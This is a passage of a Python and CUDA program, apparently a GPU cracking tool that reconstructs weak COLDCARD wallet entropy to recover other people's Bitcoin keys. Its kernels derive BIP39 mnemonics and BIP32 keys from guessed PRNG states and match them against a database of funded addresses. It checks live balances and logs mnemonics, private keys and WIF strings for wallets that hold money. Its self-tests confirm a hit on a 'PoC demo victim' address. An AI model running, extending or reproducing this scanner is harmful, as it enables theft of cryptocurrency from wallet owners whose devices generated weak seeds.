    if (!cc_raw32(pad, nn, dd, chip_skip, mixer_skip, raw)) return;
    u8 ent[32];
    sha256_small(raw, 32, ent);
    cc_from_entropy(ent, pad, gtab, wwords, woff, db20, n20,
                    hit_count, hits, max_hits, NULL);
}

// ------------------------------------------------------------------
// Kernels
// ------------------------------------------------------------------

// 正式扫描：每线程一个 pad（同一 launch 共享 n/d/skip 组合）
// launch_bounds(128,6)：默认 255 寄存器只有 12.5% 占用率，限寄存器换占用率
// （实测 +20% 以上）
extern "C" __launch_bounds__(128, 6) __global__ void cc_hunt(const u32* pads, u32 nn, u32 dd,
                                   u32 chip_skip, u32 mixer_skip,
                                   const u32* gtab, const u8* wwords,
                                   const u32* woff,
                                   const u8* db20, u64 n20,
                                   u32* hit_count, u32* hits, u32 max_hits,
                                   u32 nthreads) {
    u32 idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= nthreads) return;
    cc_candidate(pads[idx], nn, dd, chip_skip, mixer_skip, gtab, wwords, woff,
                 db20, n20, hit_count, hits, max_hits);
}

// 自检 1：SHA512 对拍（消息 stride 384B）
extern "C" __global__ void test_sha512(const u8* msgs, const u32* lens,
                                       u8* out, u32 n) {
    u32 idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= n) return;
    sha512_small(msgs + (size_t)idx * 384, (int)lens[idx],
                 out + (size_t)idx * 64);
}

// 自检 2：HMAC-SHA512 对拍（key/msg stride 均 384B，含 key > 128B 分支）
extern "C" __global__ void test_hmac512(const u8* keys, const u32* klens,
                                        const u8* msgs, const u32* mlens,
                                        u8* out, u32 n) {
    u32 idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= n) return;
    u64 ip[8], op[8];
    hmac512_key_mid(keys + (size_t)idx * 384, (int)klens[idx], ip, op);
    hmac512_mid(ip, op, msgs + (size_t)idx * 384, (int)mlens[idx],
                out + (size_t)idx * 64);
}

// 自检 3：PBKDF2-HMAC-SHA512 x2048（salt="mnemonic"，dklen=64 单块）
extern "C" __launch_bounds__(128, 6) __global__ void test_pbkdf2(const u8* pws, const u32* lens,
                                       u8* out, u32 n) {
    u32 idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= n) return;
    u64 ip[8], op[8];
    hmac512_key_mid(pws + (size_t)idx * 384, (int)lens[idx], ip, op);
    pbkdf2_f(ip, op, 1u, out + (size_t)idx * 64);
}

// 自检 4：Yasmarang 链对拍。输出每组 33B（valid || raw32）
extern "C" __global__ void test_raw32(const u32* pads, u32 nn, u32 dd,
                                      const u32* cskips, const u32* mskips,
                                      u8* out, u32 n) {
    u32 idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= n) return;
    u8* o = out + (size_t)idx * 33;
    int v = cc_raw32(pads[idx], nn, dd, cskips[idx], mskips[idx], o + 1);
    o[0] = (u8)v;
}

// 自检 5：助记词构造对拍。输入熵 stride 32B，输出 stride 256B（NUL 结尾）
extern "C" __global__ void test_mnemonic(const u8* ents, const u8* wwords,
                                         const u32* woff, u8* out, u32 n) {
    u32 idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= n) return;
    const u8* ent = ents + (size_t)idx * 32;
    u8 tmp[32];
    sha256_small(ent, 32, tmp);
    u8* o = out + (size_t)idx * 256;
    int len = build_mnemonic(ent, tmp[0], wwords, woff, o);
    o[len] = 0;
}

// 自检 6：熵 -> 3*NIDX 个 20B 键全链对拍。输出每组 1+3*NIDX*20 B
extern "C" __launch_bounds__(128, 6) __global__ void test_pipeline(
        const u8* ents, const u32* gtab,
        const u8* wwords, const u32* woff, u8* out, u32 n) {
    u32 idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= n) return;
    cc_from_entropy(ents + (size_t)idx * 32, 0, gtab, wwords, woff,
                    NULL, 0, NULL, NULL, 0,
                    out + (size_t)idx * (1 + 3 * NIDX * 20));
}
"""

# ----------------------------------------------------------------------
# 主机侧：编译 / 词表 / CPU 参考管线
# ----------------------------------------------------------------------
_CC_CACHE = {}


def compile_cc(nidx: int = 3):
    """NVRTC 编译（gpu_hunt 同款策略：NVRTC>=12.8 显式 -arch=sm_120 原生
    SASS，老版本回退 compute_90 PTX 驱动 JIT）。STRIDE 固定 8（本扫描器
    不用步进扫描，仅为让 gpu_hunt 的 stride 内核以小局部数组编译通过）。"""
    if nidx in _CC_CACHE:
        return _CC_CACHE[nidx]
    from cupy.cuda import nvrtc
    src = GPU_CUDA_SRC.replace("// @STRIDE_DEFINE@", "#define STRIDE 8")
    src += CC_CUDA_SRC.replace("// @NIDX_DEFINE@", f"#define NIDX {nidx}")
    ver = nvrtc.getVersion()
    attempts = []
    if ver >= (12, 8):
        attempts.append((("-arch=sm_120",), "native sm_120 SASS"))
        attempts.append(((), "cupy default arch"))
    else:
        attempts.append(((), "PTX compute_90 (driver JIT)"))
    errors = []
    for opts, desc in attempts:
        try:
            if desc.startswith("PTX"):
                _cp_compiler._use_ptx = True
            mod = cp.RawModule(code=src, options=opts)
            # 栈：PBKDF2/HMAC 调用链局部数组 ~1.5KB + 全展开溢出，给足余量
            stack = 16 * 1024
            if cp.cuda.runtime.deviceGetLimit(0) < stack:
                cp.cuda.runtime.deviceSetLimit(0, stack)  # cudaLimitStackSize
            print(f"[OK] CUDA compiled (NVRTC {ver[0]}.{ver[1]}, {desc}"
                  f", NIDX={nidx}, stack>={stack // 1024}KB/thread)")
            _CC_CACHE[nidx] = mod
            return mod
        except Exception as e:
            errors.append(f"{desc}: {type(e).__name__}: {str(e)[:300]}")
    print("[WARN] NVRTC compile failed:\n  " + "\n  ".join(errors))
    raise RuntimeError("CUDA compile failed")


def load_wordlist_gpu():
    """BIP39 词表 -> (词字节流, 2049 偏移表) 显存数组。"""
    words = btc_key._load_wordlist()
    blob = b"".join(w.encode("ascii") for w in words)
    off = np.zeros(2049, dtype=np.uint32)
    pos = 0
    for i, w in enumerate(words):
        off[i] = pos
        pos += len(w.encode("ascii"))
    off[2048] = pos
    assert pos == len(blob)
    return cp.asarray(np.frombuffer(blob, dtype=np.uint8).copy()), \
        cp.asarray(off)


def cpu_pipeline(entropy: bytes, nidx: int = 3):
    """CPU 参考：熵 -> (助记词, {(path_id, index): (key20, privkey)})。
    全部走 vulnscan 的精确实现（_ckd/_pub_c），是 GPU 的唯一对拍基准。"""
    mn = entropy_to_mnemonic(entropy)
    seed = mnemonic_seed(mn)
    i64 = hmac_mod.new(b"Bitcoin seed", seed, hashlib.sha512).digest()
    mk = int.from_bytes(i64[:32], "big")
    out = {}
    if mk == 0 or mk >= N:
        return mn, out
    for pth, (purpose, _atype) in enumerate(PATHS):
        node = (mk, i64[32:])
        for idx in (purpose + _H, _H, _H):      # m/purpose'/0'/0'
            node = _ckd(*node, idx)
            if node is None:
                break
        if node is None:
            continue
        n1 = _ckd(*node, 0)                     # change = 0
        if n1 is None:
            continue
        for i in range(nidx):
            n2 = _ckd(*n1, i)
            if n2 is None:
                continue
            k = n2[0]
            h = hash160(_pub_c(k))
            key20 = h if purpose != 49 else hash160(b"\x00\x14" + h)
            out[(pth, i)] = (key20, k)
    return mn, out


# ----------------------------------------------------------------------
# skip 组合解析与扫描调度
# ----------------------------------------------------------------------
def parse_skips(spec: str):
    """--skips 语法：逗号分隔；'a' 或 'a-b' = 同步模型（chip=mixer）；
    'c:m' / 'c1-c2:m1-m2' = chip 范围 x mixer 范围笛卡尔积。
    默认 '0-30,3103:3135-3195' = 31 + 61 = 92 个组合。"""
    combos = []

    def rng(s):
        a, _, b = s.partition("-")
        return range(int(a), int(b or a) + 1)

    for part in spec.split(","):
        part = part.strip()
        if not part:
            continue
        c, sep, m = part.partition(":")
        if sep:
            combos += [(ci, mi) for ci in rng(c) for mi in rng(m)]
        else:
            combos += [(v, v) for v in rng(c)]
    seen, uniq = set(), []
    for cb in combos:
        if cb not in seen:
            seen.add(cb)
            uniq.append(cb)
    if not uniq:
        raise ValueError("--skips 为空")
    return uniq


def load_cc_state(path: str, skips_spec: str, shuffle: bool) -> dict:
    """断点续跑。combo_order = skip 组合的扫描顺序（shuffle 时随机置换，
    一旦创建存入状态保持不变）；cur_base = 当前组合的随机 pad 起点。"""
    st = None
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                st = json.load(f)
        except (json.JSONDecodeError, OSError):
            st = None
    n_combo = len(parse_skips(skips_spec))
    if not st or st.get("skips_spec") != skips_spec or \
            st.get("shuffle") != shuffle or \
            len(st.get("combo_order", [])) != n_combo:
        if st:
            print("[WARN] skips/shuffle config differs from state file, "
                  "schedule progress reset (total_candidates/hits kept)")
        order = list(range(n_combo))
        if shuffle:
            secrets.SystemRandom().shuffle(order)
        st = {"total_candidates": (st or {}).get("total_candidates", 0),
              "hits": (st or {}).get("hits", 0),
              "seconds": (st or {}).get("seconds", 0.0),
              "skips_spec": skips_spec, "shuffle": shuffle,
              "combo_order": order, "order_pos": 0,
              "cur_base": secrets.randbelow(FULL_PADS) if shuffle else 0,
              "cur_off": 0, "skips_done": []}
    return st


# ----------------------------------------------------------------------
# 命中处理（GPU 库命中 -> CPU 重算复核 -> raw 落盘 -> 库确认 -> 余额）
# ----------------------------------------------------------------------
RAW_HEADER = ["timestamp", "pad32", "n", "d", "chip_skip", "mixer_skip",
              "path", "index", "mnemonic", "privkey_hex", "wif_compressed",
              "address_type", "key20_hex", "address",
              "balance_sat", "balance_btc", "tx_count"]
MAIN_HEADER = ["timestamp", "method", "extra", "mnemonic", "path",
               "privkey_hex", "wif_compressed", "address", "address_type",
               "key20_hex", "balance_sat", "balance_btc", "tx_count"]


def _raw_path(out_path: str) -> str:
    return out_path[:-4] + "_raw.csv" if out_path.endswith(".csv") \
        else out_path + "_raw.csv"


def log_raw_hit_cc(out_path: str, pad: int, nn: int, dd: int,
                   cs: int, ms: int, pth: int, idx: int, mnemonic: str,
                   k: int, atype: str, key20: bytes, addr: str):
    """库命中 CPU 复核通过后即刻落盘（open/append/close 立即刷盘，崩溃不丢）。
    余额 3 列留空，API 确认后由 update_raw_balance_cc 原子回填。"""
    path = _raw_path(out_path)
    new = not os.path.exists(path) or os.path.getsize(path) == 0
    with open(path, "a", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        if new:
            w.writerow(RAW_HEADER)
        w.writerow([datetime.now().isoformat(timespec="seconds"),
                    pad, nn, dd, cs, ms, PATH_STR[pth].format(idx), idx,
                    mnemonic, f"{k:064x}", private_key_to_wif(k, True),
                    atype, key20.hex(), addr, "", "", ""])


def update_raw_balance_cc(out_path: str, pad: int, pth: int, idx: int,
                          addr: str, info: dict):
    """API 确认后回填 raw CSV 的余额 3 列（按 pad+path+index 定位行）。"""
    path = _raw_path(out_path)
    try:
        with open(path, newline="", encoding="utf-8") as f:
            rows = list(csv.reader(f))
    except OSError:
        return
    path_str = PATH_STR[pth].format(idx)
    changed = False
    for r in rows[1:]:
        if len(r) >= 14 and r[1] == str(pad) and r[6] == path_str \
                and r[13] == addr:
            r += [""] * (len(RAW_HEADER) - len(r))
            r[-3:] = [str(info["balance_sat"]),
                      f"{info['balance_sat'] / 1e8:.8f}", str(info["tx_count"])]
            changed = True
    if changed:
        tmp = path + ".tmp"
        with open(tmp, "w", newline="", encoding="utf-8") as f:
            csv.writer(f).writerows(rows)
        os.replace(tmp, path)


class HitRecorderCC:
    """主命中 CSV（含助记词）；余额 0 也写，extra 标 zero_balance。"""

    def __init__(self, path: str = HITS_FILE, api: bool = True):
        self.path = path
        self.checker = BalanceChecker(min_interval=0.2) if api else None
        if not os.path.exists(path) or os.path.getsize(path) == 0:
            with open(path, "w", newline="", encoding="utf-8") as f:
                csv.writer(f).writerow(MAIN_HEADER)

    def record(self, row: list):
        with open(self.path, "a", newline="", encoding="utf-8") as f:
            csv.writer(f).writerow(row)


def process_hits_cc(buf: np.ndarray, combo, args, db_local: FundedDB,
                    recorder: HitRecorderCC) -> int:
    """处理一次 launch 的回传命中。buf 每行 (pad, path_id, index)。
    CPU 用 vulnscan 全链重算复核 -> raw 落盘 -> FundedDB 确认 -> 余额 ->
    主 CSV。返回有效（余额>0）命中数。"""
    cs, ms = combo
    valid = 0
    seen = set()
    for row in buf:
        pad, pth, idx = int(row[0]), int(row[1]), int(row[2])
        if (pad, pth, idx) in seen:
            continue
        seen.add((pad, pth, idx))
        ent = coldcard_entropy(pad, args.nn, args.dd, cs, ms)
        if ent is None:
            print(f"[WARN] GPU hit but CPU entropy chain invalid (bug): pad={pad}")
            continue
        mn, keys = cpu_pipeline(ent, args.indices)
        if (pth, idx) not in keys:
            print(f"[WARN] GPU hit but CPU derivation missing leaf (bug): pad={pad} "
                  f"path={pth} idx={idx}")
            continue
        key20, k = keys[(pth, idx)]
        atype = ADDR_TYPE[pth]
        addr = address_from_key(atype, key20)
        path_str = PATH_STR[pth].format(idx)
        # 先落盘 raw（崩溃不丢）
        log_raw_hit_cc(args.out, pad, args.nn, args.dd, cs, ms, pth, idx,
                       mn, k, atype, key20, addr)
        print(f"[OK] GPU DB hit (raw saved): pad={pad} skip=({cs},{ms}) "
              f"{path_str} -> {addr}")
        if key20 not in db_local:
            print(f"[WARN] CPU recheck not in local DB (possible bug): {addr}")
            continue
        # API 查实时余额
        info = {"balance_sat": 0, "tx_count": 0}
        if recorder.checker:
            while True:
                try:
                    info = recorder.checker.query(addr)
                    break
                except Exception as e:
                    print(f"[WARN] balance confirm query failed: {e}, retry in 30s...")
                    time.sleep(30)
            update_raw_balance_cc(args.out, pad, pth, idx, addr, info)
        zero = info["balance_sat"] <= 0
        extra = (f"pad={pad} chip_skip={cs} mixer_skip={ms}"
                 + (f" n={args.nn} d={args.dd}" if (args.nn or args.dd) else "")
                 + (" zero_balance" if zero else ""))
        recorder.record([datetime.now().isoformat(timespec="seconds"),
                         "gpu_coldcard", extra, mn, path_str, f"{k:064x}",
                         private_key_to_wif(k, True), addr, atype,
                         key20.hex(), info["balance_sat"],
                         f"{info['balance_sat'] / 1e8:.8f}", info["tx_count"]])
        if zero:
            print(f"[OK] DB hit but live balance is 0 (spent after dump): {addr}, "
                  f"written to CSV for reference (extra has zero_balance)")
        else:
            valid += 1
            print(f"[HIT] balance {info['balance_sat'] / 1e8:.8f} BTC @ {addr}"
                  f" ({atype} {path_str})\n      mnemonic: {mn}\n"
                  f"      WIF: {private_key_to_wif(k, True)}")
    return valid

# ----------------------------------------------------------------------
# 离线自检：SHA512/HMAC/PBKDF2 对 hashlib；链/助记词/管线对 vulnscan
# ----------------------------------------------------------------------
def selftest(args):
    t0 = time.time()
    nidx = args.indices
    mod = compile_cc(nidx)
    print(f"[OK] compile done ({time.time() - t0:.1f}s)")
    gtab = cp.asarray(build_g_table_np())
    wwords, woff = load_wordlist_gpu()
    rng = np.random.default_rng(20260814)

    # ---- 1. SHA512 对拍 hashlib（含空消息/跨块/384B 上限） ----
    msgs = [b"", b"abc", b"\x00" * 111, b"\x00" * 112, os.urandom(127),
            os.urandom(128), os.urandom(129), os.urandom(300),
            os.urandom(384)]
    msgs += [os.urandom(int(rng.integers(0, 385))) for _ in range(50)]
    n = len(msgs)
    buf = np.zeros((n, 384), dtype=np.uint8)
    lens = np.zeros(n, dtype=np.uint32)
    for i, m in enumerate(msgs):
        buf[i, :len(m)] = np.frombuffer(m, dtype=np.uint8)
        lens[i] = len(m)
    out = cp.zeros((n, 64), dtype=cp.uint8)
    launch(mod.get_function("test_sha512"), n,
           (cp.asarray(buf), cp.asarray(lens), out, np.uint32(n)))
    got = out.get()
    for i, m in enumerate(msgs):
        want = hashlib.sha512(m).digest()
        assert bytes(got[i]) == want, f"SHA512 对拍失败 #{i} len={len(m)}"
    print(f"[OK] selftest 1: GPU SHA512 == hashlib ({n} cases, incl "
          f"empty/111/112/128/block-boundary)")

    # ---- 2. HMAC-SHA512 对拍 hmac（含 key > 128B 必走预哈希分支） ----
    keys = [b"", b"key", os.urandom(32), os.urandom(128), os.urandom(129),
            os.urandom(200), ("abandon " * 11 + "about").encode()]
    hmsgs = [b"", b"msg", os.urandom(37), os.urandom(64), os.urandom(120),
             os.urandom(300)]
    cases = [(k, m) for k in keys for m in hmsgs]
    cases += [(os.urandom(int(rng.integers(0, 385))),
               os.urandom(int(rng.integers(0, 385)))) for _ in range(30)]
    n = len(cases)
    kbuf = np.zeros((n, 384), dtype=np.uint8)
    mbuf = np.zeros((n, 384), dtype=np.uint8)
    klens = np.zeros(n, dtype=np.uint32)
    mlens = np.zeros(n, dtype=np.uint32)
    for i, (k, m) in enumerate(cases):
        kbuf[i, :len(k)] = np.frombuffer(k, dtype=np.uint8)
        mbuf[i, :len(m)] = np.frombuffer(m, dtype=np.uint8)
        klens[i], mlens[i] = len(k), len(m)
    out = cp.zeros((n, 64), dtype=cp.uint8)
    launch(mod.get_function("test_hmac512"), n,
           (cp.asarray(kbuf), cp.asarray(klens), cp.asarray(mbuf),
            cp.asarray(mlens), out, np.uint32(n)))
    got = out.get()
    for i, (k, m) in enumerate(cases):
        want = hmac_mod.new(k, m, hashlib.sha512).digest()
        assert bytes(got[i]) == want, \
            f"HMAC-SHA512 对拍失败 #{i} klen={len(k)} mlen={len(m)}"
    print(f"[OK] selftest 2: GPU HMAC-SHA512 == hmac ({n} cases, incl key "
          f"0/128/129/200B and real mnemonic)")

    # ---- 3. PBKDF2-HMAC-SHA512 x2048 对拍 hashlib ----
    pws = [b"password",
           ("abandon " * 11 + "about").encode(),   # 真实 24 词助记词 >128B
           os.urandom(64), os.urandom(200)]
    n = len(pws)
    pbuf = np.zeros((n, 384), dtype=np.uint8)
    plens = np.zeros(n, dtype=np.uint32)
    for i, p in enumerate(pws):
        pbuf[i, :len(p)] = np.frombuffer(p, dtype=np.uint8)
        plens[i] = len(p)
    out = cp.zeros((n, 64), dtype=cp.uint8)
    launch(mod.get_function("test_pbkdf2"), n,
           (cp.asarray(pbuf), cp.asarray(plens), out, np.uint32(n)))
    got = out.get()
    for i, p in enumerate(pws):
        want = hashlib.pbkdf2_hmac("sha512", p, b"mnemonic", 2048, 64)
        assert bytes(got[i]) == want, f"PBKDF2 对拍失败 #{i} len={len(p)}"
    print(f"[OK] selftest 3: GPU PBKDF2-HMAC-SHA512 x2048 == hashlib "
          f"({n} cases, incl >128B password)")

    # ---- 4. Yasmarang 链对拍 vulnscan.coldcard_raw32（随机 pad/skip x100） ----
    n = 100
    pads = rng.integers(0, 1 << 32, size=n, dtype=np.uint32)
    cs = rng.choice([0, 1, 2, 7, 15, 30, 3103], size=n).astype(np.uint32)
    ms = np.array([int(c) if rng.random() < 0.5
                   else int(rng.integers(3135, 3196)) for c in cs],
                  dtype=np.uint32)
    out = cp.zeros((n, 33), dtype=cp.uint8)
    launch(mod.get_function("test_raw32"), n,
           (cp.asarray(pads), np.uint32(0), np.uint32(0),
            cp.asarray(cs), cp.asarray(ms), out, np.uint32(n)))
    got = out.get()
    n_valid = 0
    for i in range(n):
        want = coldcard_raw32(int(pads[i]), 0, 0, int(cs[i]), int(ms[i]))
        if want is None:
            assert got[i, 0] == 0, f"raw32 有效位不一致 #{i}"
        else:
            assert got[i, 0] == 1 and bytes(got[i, 1:]) == want, \
                f"raw32 对拍失败 #{i}"
            n_valid += 1
    # 演示向量的 n/d 非零分支也要覆盖
    pads2 = np.array([(POC["uid32"] ^ POC["systick"]) & 0xFFFFFFFF,
                      12345, 0xDEADBEEF], dtype=np.uint32)
    cs2 = np.array([POC["chip_skip"], 3, 3103], dtype=np.uint32)
    ms2 = np.array([POC["mixer_skip"], 5, 3190], dtype=np.uint32)
    out = cp.zeros((3, 33), dtype=cp.uint8)
    launch(mod.get_function("test_raw32"), 3,
           (cp.asarray(pads2), np.uint32(POC["rtc_tr"]),
            np.uint32(POC["rtc_ssr"]), cp.asarray(cs2), cp.asarray(ms2),
            out, np.uint32(3)))
    got = out.get()
    for i in range(3):
        want = coldcard_raw32(int(pads2[i]), POC["rtc_tr"], POC["rtc_ssr"],
                              int(cs2[i]), int(ms2[i]))
        assert (got[i, 0] == 0) == (want is None) and \
               (want is None or bytes(got[i, 1:]) == want), \
            f"raw32 n/d 非零对拍失败 #{i}"
    print(f"[OK] selftest 4: GPU Yasmarang dual-gen + skip fast-forward == "
          f"vulnscan (100 random + 3 nonzero-n/d cases, valid {n_valid}/100)")

    # ---- 5. 助记词构造对拍 btc_key.entropy_to_mnemonic ----
    n = 50
    ents = np.frombuffer(os.urandom(32 * n), dtype=np.uint8).reshape(n, 32)
    out = cp.zeros((n, 256), dtype=cp.uint8)
    launch(mod.get_function("test_mnemonic"), n,
           (cp.asarray(ents), wwords, woff, out, np.uint32(n)))
    got = out.get()
    for i in range(n):
        mn_gpu = bytes(got[i]).split(b"\x00")[0].decode()
        want = entropy_to_mnemonic(bytes(ents[i]))
        assert mn_gpu == want, f"助记词对拍失败 #{i}:\n  {mn_gpu}\n  {want}"
    print(f"[OK] selftest 5: GPU BIP39 mnemonic build == entropy_to_mnemonic"
          f" ({n} random entropy cases, VRAM wordlist lookup)")

    # ---- 6. 全链管线对拍：熵 -> 3*NIDX 个 20B 键 == vulnscan 参考 ----
    n = 8
    ents = np.frombuffer(os.urandom(32 * n), dtype=np.uint8).reshape(n, 32)
    osz = 1 + 3 * nidx * 20
    out = cp.zeros((n, osz), dtype=cp.uint8)
    launch(mod.get_function("test_pipeline"), n,
           (cp.asarray(ents), gtab, wwords, woff, out, np.uint32(n)))
    got = out.get()
    for i in range(n):
        mn, keys = cpu_pipeline(bytes(ents[i]), nidx)
        assert got[i, 0] == 1, f"管线主密钥无效 #{i}（概率事件，请重跑）"
        for pth in range(3):
            for j in range(nidx):
                gk = bytes(got[i, 1 + (pth * nidx + j) * 20:
                               1 + (pth * nidx + j) * 20 + 20])
                if (pth, j) not in keys:
                    assert not any(gk), f"叶 ({pth},{j}) 应无效 #{i}"
                    continue
                assert gk == keys[(pth, j)][0], \
                    f"管线 key20 不一致 #{i} path={pth} idx={j}"
        assert len(keys) == 3 * nidx, f"CPU 侧有无效叶 #{i}（概率事件）"
    print(f"[OK] selftest 6: GPU full chain (mnemonic->PBKDF2->BIP32->"
          f"3paths x{nidx}addr) == vulnscan reference ({n} entropy x "
          f"{3 * nidx} keys)")

    # ---- 7. 端到端合成库：100 个已知 (pad,skip) 必须全部找回 ----
    e2e_combos = [(0, 0), (5, 5), (3103, 3140)]
    known = []   # (pad, combo, pth, idx, key20)
    tries = 0
    while len(known) < 100:
        pad = int(rng.integers(0, 1 << 18))
        combo = e2e_combos[int(rng.integers(0, 3))]
        ent = coldcard_entropy(pad, 0, 0, combo[0], combo[1])
        if ent is None:
            continue
        _mn, keys = cpu_pipeline(ent, nidx)
        if len(keys) != 3 * nidx:
            continue
        pth = int(rng.integers(0, 3))
        idx = int(rng.integers(0, nidx))
        known.append((pad, combo, pth, idx, keys[(pth, idx)][0]))
        tries += 1
    entries = [k[4] for k in known] + [os.urandom(20) for _ in range(999)]
    db = np.frombuffer(b"".join(sorted(entries)), dtype=np.uint8).copy()
    db_gpu = cp.asarray(db)
    hits_gpu = cp.zeros(MAX_HITS_PER_LAUNCH * 3, dtype=cp.uint32)
    total_found = set()
    for combo in e2e_combos:
        pads_all = np.arange(1 << 18, dtype=np.uint32)
        hit_count = cp.zeros(1, dtype=cp.uint32)
        launch(mod.get_function("cc_hunt"), len(pads_all),
               (cp.asarray(pads_all), np.uint32(0), np.uint32(0),
                np.uint32(combo[0]), np.uint32(combo[1]), gtab, wwords, woff,
                db_gpu, np.uint64(len(entries)), hit_count, hits_gpu,
                np.uint32(MAX_HITS_PER_LAUNCH), np.uint32(len(pads_all))))
        cnt = int(hit_count.get()[0])
        buf = hits_gpu[:min(cnt, MAX_HITS_PER_LAUNCH) * 3].get().reshape(-1, 3)
        total_found |= {(int(r[0]), combo, int(r[1]), int(r[2]))
                        for r in buf}
    want_set = {(p, c, pt, ix) for p, c, pt, ix, _k in known}
    assert want_set <= total_found, \
        f"端到端命中缺失: {sorted(want_set - total_found)[:5]}"
    assert len(total_found) == len(want_set), \
        f"多出了意外命中: {sorted(total_found - want_set)[:5]}"
    print(f"[OK] selftest 7: e2e synthetic DB: all 100 known "
          f"(pad,skip,path,index) recovered, no more no less "
          f"(incl 3103/3140 big skip)")

    # ---- 8. DK27ss PoC 演示受害者：GPU 扫包含该点的区间必须命中 ----
    pad_poc = (POC["uid32"] ^ POC["systick"]) & 0xFFFFFFFF
    # 先用 CPU 参考独立确认该向量的目标 key20（对拍 vulnscan 本身）
    _hrp, wver, witprog = decode_segwit_address(POC["address"])
    assert wver == 0 and len(witprog) == 20
    ent = coldcard_entropy(pad_poc, POC["rtc_tr"], POC["rtc_ssr"],
                           POC["chip_skip"], POC["mixer_skip"])
    assert ent is not None
    _mn, keys = cpu_pipeline(ent, 1)
    assert keys[(2, 0)][0] == witprog, "CPU 参考未复现 PoC 目标（vulnscan 回归）"
    db = np.frombuffer(b"".join(sorted([witprog] + [os.urandom(20)
                        for _ in range(999)])), dtype=np.uint8).copy()
    db_gpu = cp.asarray(db)
    lo = max(0, pad_poc - 512)
    pads_all = np.arange(lo, pad_poc + 513, dtype=np.uint64).astype(np.uint32)
    hit_count = cp.zeros(1, dtype=cp.uint32)
    launch(mod.get_function("cc_hunt"), len(pads_all),
           (cp.asarray(pads_all), np.uint32(POC["rtc_tr"]),
            np.uint32(POC["rtc_ssr"]), np.uint32(POC["chip_skip"]),
            np.uint32(POC["mixer_skip"]), gtab, wwords, woff,
            db_gpu, np.uint64(len(entries)), hit_count, hits_gpu,
            np.uint32(MAX_HITS_PER_LAUNCH), np.uint32(len(pads_all))))
    cnt = int(hit_count.get()[0])
    buf = hits_gpu[:min(cnt, MAX_HITS_PER_LAUNCH) * 3].get().reshape(-1, 3)
    found = {(int(r[0]), int(r[1]), int(r[2])) for r in buf}
    assert (pad_poc, 2, 0) in found, f"PoC 受害者未命中: cnt={cnt} {found}"
    print(f"[OK] selftest 8: DK27ss PoC demo victim GPU hit (pad={pad_poc} "
          f"= uid32^systick, skip=(2,0), n/d=535478/256 -> m/84'/0'/0'/0/0 "
          f"-> {POC['address']})")

    print(f"\ncoldcard_hunt selftest all passed [OK] (total {time.time() - t0:.1f}s)")


# ----------------------------------------------------------------------
# 基准模式
# ----------------------------------------------------------------------
def bench(args):
    mod = compile_cc(args.indices)
    gtab = cp.asarray(build_g_table_np())
    wwords, woff = load_wordlist_gpu()
    if args.bench_db:
        db_gpu, n20 = load_db_gpu(args.data_dir)   # 全流程（含查库）
    else:
        db_gpu, n20 = cp.zeros(20, dtype=cp.uint8), 0
    combos = parse_skips(args.skips)
    cs, ms = combos[0]
    hit_count = cp.zeros(1, dtype=cp.uint32)
    hits_gpu = cp.zeros(8, dtype=cp.uint32)
    kern = mod.get_function("cc_hunt")
    n_cand = args.keys_per_launch
    rng = np.random.default_rng(secrets.randbelow(1 << 63))
    print(f"[OK] bench mode: {n_cand:,} candidates/launch (1 candidate = 1 skip "
          f"combo + 3 paths x {args.indices} addresses, ~4100 SHA512 compressions "
          f"+ 15 k*G (3 Montgomery batch inversions = 3 fp_inv))"
          f", db_lookup={'on' if args.bench_db else 'off'}, skip=({cs},{ms}), "
          f"warmup 2 batches...")

    def one_launch():
        pads = rng.integers(0, 1 << 32, size=n_cand, dtype=np.uint32)
        launch(kern, n_cand,
               (cp.asarray(pads), np.uint32(0), np.uint32(0),
                np.uint32(cs), np.uint32(ms), gtab, wwords, woff,
                db_gpu, np.uint64(n20), hit_count, hits_gpu,
                np.uint32(8), np.uint32(n_cand)))

    for _ in range(2):
        one_launch()
    cp.cuda.Device().synchronize()
    total = 0
    t0 = time.time()
    while time.time() - t0 < args.bench_seconds:
        one_launch()
        cp.cuda.Device().synchronize()   # 每批同步，防止主机超前排队
        total += n_cand
    el = time.time() - t0
    rate = total / el
    space = FULL_PADS * len(combos)
    print(f"[OK] bench result: {total:,} candidates / {el:.1f}s = "
          f"{rate:,.0f} cand/s "
          f"({rate / 1e3:.0f} Kcand/s, {rate * 3 * args.indices / 1e6:.2f} "
          f"Maddr-keys/s)")
    print(f"[OK] full space = 2^32 pad x {len(combos)} skip combos = "
          f"{space:.3e} candidates"
          f" | ETA at current rate ~{space / rate / 86400:,.1f} days")


# ----------------------------------------------------------------------
# 正式扫描模式
# ----------------------------------------------------------------------
def run_hunt(args):
    combos = parse_skips(args.skips)
    mod = compile_cc(args.indices)
    gtab = cp.asarray(build_g_table_np())
    wwords, woff = load_wordlist_gpu()
    db_gpu, n20 = load_db_gpu(args.data_dir)
    db_local = FundedDB(args.data_dir)   # CPU 复核用 mmap
    db_local.open()
    state = load_cc_state(args.state, args.skips, args.shuffle)
    recorder = HitRecorderCC(args.out, api=not args.no_api)
    kern = mod.get_function("cc_hunt")
    hits_gpu = cp.zeros(MAX_HITS_PER_LAUNCH * 3, dtype=cp.uint32)
    n_cand = args.keys_per_launch

    n_done_combo = len(state["skips_done"])
    print(f"[OK] COLDCARD scan started | {n_cand:,} candidates/launch | skip "
          f"combos {len(combos)} (done {n_done_combo}) | out: {args.out}")
    print(f"[OK] pad order: {'random-base stride (--shuffle)' if state['shuffle'] else 'sequential'}"
          f" | history total candidates {state['total_candidates']:,} | hits {state['hits']}")
    print("[OK] hint: Ctrl+C to stop (progress saved instantly).")

    session = 0
    session_hits = 0
    t_start = time.time()
    last_report = t_start
    seconds_mark = t_start
    try:
        while True:
            if args.limit and session >= args.limit:
                break
            if state["order_pos"] >= len(state["combo_order"]):
                print("[OK] all skip combos done (2^32 x "
                      f"{len(combos)} candidates), scan finished")
                break
            combo_idx = state["combo_order"][state["order_pos"]]
            cs, ms = combos[combo_idx]
            pad_start = (state["cur_base"] + state["cur_off"]) % FULL_PADS
            count = min(n_cand, FULL_PADS - pad_start,
                        FULL_PADS - state["cur_off"])
